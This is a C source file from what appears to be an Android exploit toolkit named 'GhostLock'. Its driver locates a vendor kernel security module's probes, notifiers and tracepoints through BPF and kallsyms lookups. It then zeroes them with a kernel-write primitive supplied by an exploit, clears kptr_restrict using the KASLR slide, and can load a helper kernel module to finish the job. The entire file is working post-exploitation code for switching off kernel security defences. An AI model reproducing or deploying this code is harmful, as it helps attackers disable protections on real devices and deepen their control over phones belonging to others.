/* GhostLock — shared vivo hooks_defend neutralisation driver.
 *
 * See guard_driver.h.  The child owns BTF+BPF discovery and readback; the
 * parent owns the route's kernel-write primitive.  The message protocol is
 * carried over the two existing pipes (st_fd child->parent, go_fd
 * parent->child).
 */
#define _GNU_SOURCE
#include "guard/guard_driver.h"

#include <fcntl.h>
#include <errno.h>
#include <stdarg.h>
#include <stdio.h>
#include <string.h>
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <unistd.h>

#ifndef __NR_finit_module
#define __NR_finit_module 273
#endif

#define HD_MSG_MAGIC 0x48444e53u
enum {
    HD_MSG_PLAN = 1,
    HD_MSG_RETRY = 2,
    HD_MSG_DONE = 3,
    HD_MSG_ACK = 4,
    HD_MSG_FAIL = 5,
    HD_MSG_SKIP = 6,
    HD_MSG_NEED_KPTR = 7,
};

struct hd_msg_hdr {
    uint32_t magic, kind, count;
};

struct hd_msg_target {
    uint64_t addr;
    char what[HD_WHAT_LEN];
};

struct hd_ack_msg {
    uint32_t magic, kind, count;
};

struct gd_log {
    guard_driver_log_fn fn;
    void *opaque;
};

static void gd_say(const struct gd_log *log, const char *fmt, ...)
{
    char line[640];
    va_list ap;

    if (!log || !log->fn)
        return;
    va_start(ap, fmt);
    vsnprintf(line, sizeof line, fmt, ap);
    va_end(ap);
    log->fn(log->opaque, line);
}

static void gd_hd_log(void *opaque, const char *line)
{
    const struct gd_log *log = (const struct gd_log *)opaque;

    gd_say(log, "[guard] %s", line);
}

int guard_stage_parent_resolve(int mode, const char *module_name,
                               const char *mode_label,
                               guard_driver_log_fn log, void *log_opaque)
{
    struct gd_log lg = {log, log_opaque};
    const char *label = mode_label ? mode_label : "";

    if (mode == GUARD_STAGE_MODE_OFF) {
        gd_say(&lg, "[+] guard neutralise off: %s skipped", label);
        return 0;
    }
    if (mode == GUARD_STAGE_MODE_ON) {
        gd_say(&lg, "[+] guard neutralise on: %s", label);
        return 1;
    }
    if (mode == GUARD_STAGE_MODE_AUTO) {
        char why[160] = "";
        int en = hd_auto_enable(module_name, why, sizeof why);

        gd_say(&lg, "[+] guard neutralise auto: %s enable=%d reason=%s",
               label, en, why);
        return en ? 1 : 0;
    }
    gd_say(&lg, "[-] guard neutralise: invalid mode %d", mode);
    return -1;
}

static int gd_pipe_write_all(int fd, const void *buf, size_t len)
{
    const unsigned char *p = (const unsigned char *)buf;

    while (len) {
        ssize_t n = write(fd, p, len);

        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (n == 0)
            return -1;
        p += (size_t)n;
        len -= (size_t)n;
    }
    return 0;
}

static int gd_pipe_read_all(int fd, void *buf, size_t len)
{
    unsigned char *p = (unsigned char *)buf;

    while (len) {
        ssize_t n = read(fd, p, len);

        if (n < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (n == 0)
            return -1;
        p += (size_t)n;
        len -= (size_t)n;
    }
    return 0;
}

static int gd_send_msg(int fd, uint32_t kind, const struct hd_targets *t,
                       const int *need, int nneed)
{
    struct hd_msg_hdr h;
    int i, sent = 0;

    h.magic = HD_MSG_MAGIC;
    h.kind = kind;
    h.count = (uint32_t)nneed;
    if (gd_pipe_write_all(fd, &h, sizeof h) != 0)
        return -1;
    for (i = 0; t && i < t->count && sent < nneed; i++) {
        struct hd_msg_target m;

        if (need && !need[i])
            continue;
        memset(&m, 0, sizeof m);
        m.addr = t->v[i].addr;
        snprintf(m.what, sizeof m.what, "%s", t->v[i].what);
        if (gd_pipe_write_all(fd, &m, sizeof m) != 0)
            return -1;
        sent++;
    }
    return sent == nneed ? 0 : -1;
}

static int gd_wait_ack(int fd)
{
    struct hd_ack_msg a;

    if (gd_pipe_read_all(fd, &a, sizeof a) != 0)
        return -1;
    if (a.magic != HD_MSG_MAGIC || a.kind != HD_MSG_ACK)
        return -1;
    return a.count == 0 ? 0 : -1;
}

static int gd_verify_targets(struct hd_ctx *ctx, const struct hd_targets *t,
                             int *need, int round, int gates_only,
                             const struct gd_log *log)
{
    int i, bad = 0;

    for (i = 0; i < t->count; i++) {
        uint64_t v = 0;
        int r;

        if (gates_only && !(t->v[i].flags & HD_TGT_LOAD_GATE))
            continue;
        r = hd_read64(ctx, t->v[i].addr, &v);
        if (r != 0 || v != 0) {
            need[i] = 1;
            bad++;
            gd_say(log,
                   "[!] guard: verify round=%d FAIL [%d] %s @ %#llx "
                   "rc=%d val=%#llx", round, i, t->v[i].what,
                   (unsigned long long)t->v[i].addr, r,
                   (unsigned long long)v);
        } else {
            need[i] = 0;
            gd_say(log, "[+] guard: verify round=%d ok   [%d] %s @ %#llx",
                   round, i, t->v[i].what,
                   (unsigned long long)t->v[i].addr);
        }
    }
    return bad;
}

static int gd_helper_path(const char *dir, char *out, size_t outlen)
{
    struct utsname u;
    const char *p;
    int major = 0, minor = 0, android = 0;

    if (!dir || !dir[0] || uname(&u) != 0)
        return -1;
    p = u.release;
    while (*p >= '0' && *p <= '9')
        major = major * 10 + (*p++ - '0');
    if (*p == '.')
        p++;
    while (*p >= '0' && *p <= '9')
        minor = minor * 10 + (*p++ - '0');
    p = strstr(u.release, "android");
    if (p) {
        p += 7;
        while (*p >= '0' && *p <= '9')
            android = android * 10 + (*p++ - '0');
    }
    if (!major || !android)
        return -1;
    snprintf(out, outlen, "%s/vgo-helper-android%d-%d.%d.ko", dir, android,
             major, minor);
    return access(out, R_OK) == 0 ? 0 : -1;
}

static int gd_load_helper(const char *path, const struct hd_targets *t,
                          const int *need, const struct gd_log *log)
{
    char args[1024];
    size_t off = 0;
    int i, n = 0, fd;
    long rc;
    int e;

    if (snprintf(args, sizeof args, "targets=") < 0)
        return -1;
    off = strlen("targets=");
    for (i = 0; i < t->count; i++) {
        int w;

        if (!need[i] || (t->v[i].flags & HD_TGT_LOAD_GATE))
            continue;
        w = snprintf(args + off, sizeof args - off, "%s0x%llx", n ? "," : "",
                     (unsigned long long)t->v[i].addr);
        if (w < 0 || (size_t)w >= sizeof args - off) {
            gd_say(log, "[!] guard: helper target list too long; falling back");
            return -1;
        }
        off += (size_t)w;
        n++;
    }
    if (!n)
        return 0;
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        gd_say(log, "[!] guard: helper open %s failed errno=%d", path, errno);
        return -1;
    }
    errno = 0;
    rc = syscall(__NR_finit_module, fd, args, 0);
    e = errno;
    close(fd);
    if (rc != 0) {
        gd_say(log, "[!] guard: helper load %s rc=%ld errno=%d; falling back",
               path, rc, e);
        return -1;
    }
    gd_say(log, "[+] guard: helper loaded %s targets=%d", path, n);
    return 0;
}

int guard_driver_child_run(int st_fd, int go_fd,
                           const struct guard_driver_child_config *cfg)
{
    struct gd_log log;
    struct hd_ctx ctx;
    struct hd_targets targets;
    char err[HD_ERR_LEN];
    int need[HD_MAX_TARGETS];
    int i, round, bad, lookup_rc, attempt;
    unsigned options;
    int rc = -1;

    if (!cfg || !cfg->module_name)
        return -1;
    log.fn = cfg->log;
    log.opaque = cfg->log_opaque;
    options = cfg->options;

    if (cfg->auto_mode) {
        char why[160] = "";
        int en = hd_auto_enable(cfg->module_name, why, sizeof why);

        gd_say(&log, "[+] guard child auto: enable=%d reason=%s", en, why);
        if (!en) {
            struct hd_msg_hdr h = {HD_MSG_MAGIC, HD_MSG_SKIP, 0};

            gd_say(&log,
                   "[+] guard: auto skipped (unarmed/absent); continuing");
            if (gd_pipe_write_all(st_fd, &h, sizeof h) != 0 ||
                gd_wait_ack(go_fd) != 0) {
                gd_say(&log, "[-] guard: auto skip handshake failed");
                return -1;
            }
            return 0;
        }
    }

    gd_say(&log, "[+] guard: child handshake start");
    memset(&ctx, 0, sizeof ctx);
    ctx.map_fd = -1;
    ctx.prog_fd = -1;
    if (hd_open(&ctx, err, sizeof err) != 0) {
        gd_say(&log, "[-] guard: open failed: %s", err);
        (void)gd_send_msg(st_fd, HD_MSG_FAIL, NULL, NULL, 0);
        return -1;
    }
    hd_set_log(&ctx, gd_hd_log, &log);

    /* The fake-root child is full-cap/permissive, but bpf_kallsyms_lookup_name
     * still requires kptr_restrict <= 1 (CAP_SYSLOG satisfies case 1, case 2
     * rejects everyone).  Try the lookup; on -EPERM ask the parent to zero the
     * optional kernel.symbols.kptr_restrict target and retry immediately. */
    lookup_rc = -1;
    for (attempt = 0; attempt < 3; attempt++) {
        uint64_t probe_addr = 0;

        lookup_rc = hd_lookup(&ctx, "modules", &probe_addr);
        if (lookup_rc == 0)
            break;
        if (lookup_rc == -EPERM) {
            struct hd_msg_hdr h = {HD_MSG_MAGIC, HD_MSG_NEED_KPTR, 0};

            gd_say(&log,
                   "[!] guard: bpf kallsyms lookup blocked (attempt %d, "
                   "rc=%d); requesting kptr_restrict clear", attempt + 1,
                   lookup_rc);
            if (gd_pipe_write_all(st_fd, &h, sizeof h) != 0 ||
                gd_wait_ack(go_fd) != 0) {
                gd_say(&log,
                       "[-] guard: parent could not clear kptr_restrict "
                       "(profile needs kernel.symbols.kptr_restrict)");
                goto out;
            }
            continue;
        }
        break;
    }
    if (lookup_rc != 0) {
        gd_say(&log, "[-] guard: kallsyms modules lookup failed rc=%d",
               lookup_rc);
        goto out;
    }

    if (hd_discover(&ctx, cfg->module_name, options, &targets, err,
                    sizeof err) != 0) {
        gd_say(&log, "[-] guard: discover failed: %s", err);
        (void)gd_send_msg(st_fd, HD_MSG_FAIL, NULL, NULL, 0);
        goto out;
    }
    gd_say(&log,
           "[+] guard: plan %d target(s) kprobes=%d retprobes=%d notifier=%d "
           "tp=%d", targets.count, targets.guard_kprobes,
           targets.guard_retprobes, targets.guard_notifiers,
           targets.tracepoints);
    for (i = 0; i < targets.count; i++)
        gd_say(&log, "[+] guard: target[%d] %s @ %#llx", i,
               targets.v[i].what, (unsigned long long)targets.v[i].addr);

    {
        char helper_path[256] = "";
        int helper_ready = 0;
        int n_gate = 0, n_other = 0;

        for (i = 0; i < targets.count; i++)
            need[i] = 1;
        if (cfg->helper_dir && cfg->helper_dir[0] &&
            gd_helper_path(cfg->helper_dir, helper_path,
                           sizeof helper_path) == 0) {
            for (i = 0; i < targets.count; i++) {
                if (targets.v[i].flags & HD_TGT_LOAD_GATE)
                    n_gate++;
                else
                    n_other++;
            }
            helper_ready = n_other > 0;
        }
        if (helper_ready) {
            gd_say(&log,
                   "[+] guard: helper %s (load-gate=%d helper=%d)",
                   helper_path, n_gate, n_other);
            if (n_gate) {
                int gate_need[HD_MAX_TARGETS];

                for (round = 0; round < 3; round++) {
                    int nneed = 0;

                    for (i = 0; i < targets.count; i++) {
                        gate_need[i] = (targets.v[i].flags & HD_TGT_LOAD_GATE)
                                               ? need[i]
                                               : 0;
                        if (gate_need[i])
                            nneed++;
                    }
                    if (!nneed) {
                        bad = 0;
                        break;
                    }
                    if (gd_send_msg(st_fd, round ? HD_MSG_RETRY : HD_MSG_PLAN,
                                    &targets, gate_need, nneed) != 0 ||
                        gd_wait_ack(go_fd) != 0) {
                        gd_say(&log,
                               "[-] guard: handshake transport failed "
                               "(gate round %d)", round);
                        goto out;
                    }
                    bad = gd_verify_targets(&ctx, &targets, need, round, 1,
                                            &log);
                    if (!bad)
                        break;
                }
            } else {
                bad = 0;
            }
            if (bad) {
                gd_say(&log,
                       "[!] guard: load gate incomplete; helper skipped, "
                       "falling back to writes");
            } else if (gd_load_helper(helper_path, &targets, need, &log) == 0) {
                bad = gd_verify_targets(&ctx, &targets, need, 3, 0, &log);
                if (!bad)
                    gd_say(&log,
                           "[+] guard: neutralised %d/%d target(s) verified "
                           "zero", targets.count, targets.count);
            } else {
                gd_say(&log,
                       "[!] guard: helper unavailable; falling back to writes");
                bad = 1;
            }
        } else {
            if (gd_send_msg(st_fd, HD_MSG_PLAN, &targets, need,
                            targets.count) != 0 ||
                gd_wait_ack(go_fd) != 0) {
                gd_say(&log, "[-] guard: handshake transport failed (round 0)");
                goto out;
            }
            bad = gd_verify_targets(&ctx, &targets, need, 0, 0, &log);
            if (!bad)
                gd_say(&log,
                       "[+] guard: neutralised %d/%d target(s) verified zero",
                       targets.count, targets.count);
        }
        if (bad) {
            for (round = 1; round < 3; round++) {
                int nneed = 0;

                for (i = 0; i < targets.count; i++)
                    if (need[i])
                        nneed++;
                if (!nneed)
                    break;
                if (gd_send_msg(st_fd, HD_MSG_RETRY, &targets, need,
                                nneed) != 0 ||
                    gd_wait_ack(go_fd) != 0) {
                    gd_say(&log,
                           "[-] guard: handshake transport failed (round %d)",
                           round);
                    goto out;
                }
                bad = gd_verify_targets(&ctx, &targets, need, round, 0, &log);
                if (!bad) {
                    gd_say(&log,
                           "[+] guard: neutralised %d/%d target(s) verified "
                           "zero", targets.count, targets.count);
                    break;
                }
            }
        }
    }
    for (bad = 0, i = 0; i < targets.count; i++)
        if (need[i])
            bad++;
    {
        struct hd_msg_hdr h = {HD_MSG_MAGIC, HD_MSG_DONE, (uint32_t)bad};

        if (gd_pipe_write_all(st_fd, &h, sizeof h) != 0 ||
            gd_wait_ack(go_fd) != 0) {
            gd_say(&log, "[-] guard: done handshake failed");
            goto out;
        }
    }
    if (bad == 0) {
        gd_say(&log, "[+] guard: neutralisation complete; continuing");
        rc = 0;
    }

out:
    hd_close(&ctx);
    return rc;
}

int guard_driver_parent_run(int st_fd, int go_fd,
                            const struct guard_driver_parent_config *cfg,
                            const struct kernel_write_primitive *prim)
{
    struct gd_log log;
    struct hd_msg_hdr h;
    struct hd_msg_target ents[HD_MAX_TARGETS];
    struct hd_ack_msg ack;

    if (!cfg || !prim || !prim->write_zero)
        return -1;
    log.fn = cfg->log;
    log.opaque = cfg->log_opaque;

    for (;;) {
        uint32_t i;

        if (gd_pipe_read_all(st_fd, &h, sizeof h) != 0) {
            gd_say(&log, "[-] guard: parent read header failed");
            return -1;
        }
        if (h.magic != HD_MSG_MAGIC || h.count > HD_MAX_TARGETS) {
            gd_say(&log, "[-] guard: bad message magic=%#x kind=%u count=%u",
                   h.magic, h.kind, h.count);
            return -1;
        }
        if (h.kind == HD_MSG_FAIL) {
            gd_say(&log, "[-] guard: child reported discovery/open failure");
            return -1;
        }
        if (h.kind == HD_MSG_SKIP) {
            gd_say(&log,
                   "[+] guard: child skipped neutralisation (unarmed/absent)");
            ack.magic = HD_MSG_MAGIC;
            ack.kind = HD_MSG_ACK;
            ack.count = 0;
            if (gd_pipe_write_all(go_fd, &ack, sizeof ack) != 0) {
                gd_say(&log, "[-] guard: parent skip ack failed");
                return -1;
            }
            return 0;
        }
        if (h.kind == HD_MSG_NEED_KPTR) {
            ack.magic = HD_MSG_MAGIC;
            ack.kind = HD_MSG_ACK;
            ack.count = 0;
            if (!cfg->kptr_restrict) {
                gd_say(&log,
                       "[-] guard: child needs kptr_restrict cleared but the "
                       "profile lacks kernel.symbols.kptr_restrict");
                ack.count = 1;
            } else if (!cfg->kptr_direct && !cfg->slide_known) {
                gd_say(&log,
                       "[-] guard: no KASLR slide for the kptr_restrict target");
                ack.count = 2;
            } else {
                uint64_t target = cfg->kptr_direct
                                          ? cfg->kptr_restrict
                                          : cfg->kptr_restrict + cfg->slide;

                gd_say(&log, "[+] guard: kptr_restrict target=%#llx",
                       (unsigned long long)target);
                if (prim->write_zero(prim->ctx, target, "kptr_restrict") != 0) {
                    gd_say(&log,
                           "[!] guard: kptr_restrict write exhausted retries");
                    ack.count = 2;
                } else {
                    gd_say(&log, "[+] guard: kptr_restrict cleared");
                }
            }
            if (gd_pipe_write_all(go_fd, &ack, sizeof ack) != 0) {
                gd_say(&log, "[-] guard: parent kptr ack failed");
                return -1;
            }
            continue;
        }
        if (h.kind == HD_MSG_PLAN || h.kind == HD_MSG_RETRY) {
            if (h.count &&
                gd_pipe_read_all(st_fd, ents,
                                 (size_t)h.count * sizeof ents[0]) != 0) {
                gd_say(&log, "[-] guard: parent read targets failed");
                return -1;
            }
            gd_say(&log, "[+] guard: parent planting %u target(s) kind=%s",
                   h.count, h.kind == HD_MSG_PLAN ? "plan" : "retry");
            for (i = 0; i < h.count; i++) {
                gd_say(&log, "[+] guard: plant [%u] %s @ %#llx", i,
                       ents[i].what, (unsigned long long)ents[i].addr);
                if (prim->write_zero(prim->ctx, ents[i].addr, ents[i].what) !=
                    0)
                    gd_say(&log,
                           "[!] guard: plant %s @ %#llx exhausted retries",
                           ents[i].what, (unsigned long long)ents[i].addr);
            }
            ack.magic = HD_MSG_MAGIC;
            ack.kind = HD_MSG_ACK;
            ack.count = 0;
            if (gd_pipe_write_all(go_fd, &ack, sizeof ack) != 0) {
                gd_say(&log, "[-] guard: parent ack failed");
                return -1;
            }
            continue;
        }
        if (h.kind == HD_MSG_DONE) {
            gd_say(&log, "[+] guard: child done bad=%u", h.count);
            ack.magic = HD_MSG_MAGIC;
            ack.kind = HD_MSG_ACK;
            ack.count = 0;
            if (gd_pipe_write_all(go_fd, &ack, sizeof ack) != 0) {
                gd_say(&log, "[-] guard: parent final ack failed");
                return -1;
            }
            return h.count ? -1 : 0;
        }
        gd_say(&log, "[-] guard: unknown message kind %u", h.kind);
        return -1;
    }
}
